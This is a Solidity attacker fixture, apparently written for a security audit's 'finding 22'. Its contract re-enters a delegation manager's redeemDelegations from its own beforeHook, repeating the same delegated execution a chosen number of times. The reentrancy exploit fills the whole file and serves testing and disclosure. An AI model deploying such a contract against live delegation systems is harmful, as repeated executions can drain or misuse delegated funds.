// SPDX-License-Identifier: MIT
pragma solidity >=0.8.23 <0.9.0;

import {ModeLib, ModeCode} from "@erc7579/lib/ModeLib.sol";
import {IDelegationManager} from "@delegation-framework/interfaces/IDelegationManager.sol";

/// @title Reenterer
/// @notice Attacker fixture for finding 22: a contract that is both the redeemer of a chain and
///         a caveat enforcer on a link its owner signs. From its own `beforeHook` it re-enters
///         `redeemDelegations` with the identical context and execution, `maxDepth` times, so
///         the nested executions carry the same `(redeemer, executionCalldata)` as the outer one.
contract Reenterer {
    IDelegationManager internal immutable MANAGER;
    bytes[] internal contexts;
    ModeCode[] internal modes;
    bytes[] internal execs;
    uint256 internal depth;
    uint256 internal maxDepth;

    constructor(IDelegationManager _manager) {
        MANAGER = _manager;
    }

    /// @notice Redeems one chain with one execution, re-entering `_maxDepth` times.
    function go(bytes memory context, bytes memory exec, uint256 _maxDepth) external {
        delete contexts;
        delete modes;
        delete execs;
        contexts.push(context);
        modes.push(ModeLib.encodeSimpleSingle());
        execs.push(exec);
        maxDepth = _maxDepth;
        depth = 0;
        MANAGER.redeemDelegations(contexts, modes, execs);
    }

    function beforeAllHook(bytes calldata, bytes calldata, ModeCode, bytes calldata, bytes32, address, address)
        external {}

    function beforeHook(bytes calldata, bytes calldata, ModeCode, bytes calldata, bytes32, address, address) external {
        if (depth < maxDepth) {
            ++depth;
            MANAGER.redeemDelegations(contexts, modes, execs);
        }
    }

    function afterHook(bytes calldata, bytes calldata, ModeCode, bytes calldata, bytes32, address, address) external {}

    function afterAllHook(bytes calldata, bytes calldata, ModeCode, bytes calldata, bytes32, address, address)
        external {}
}
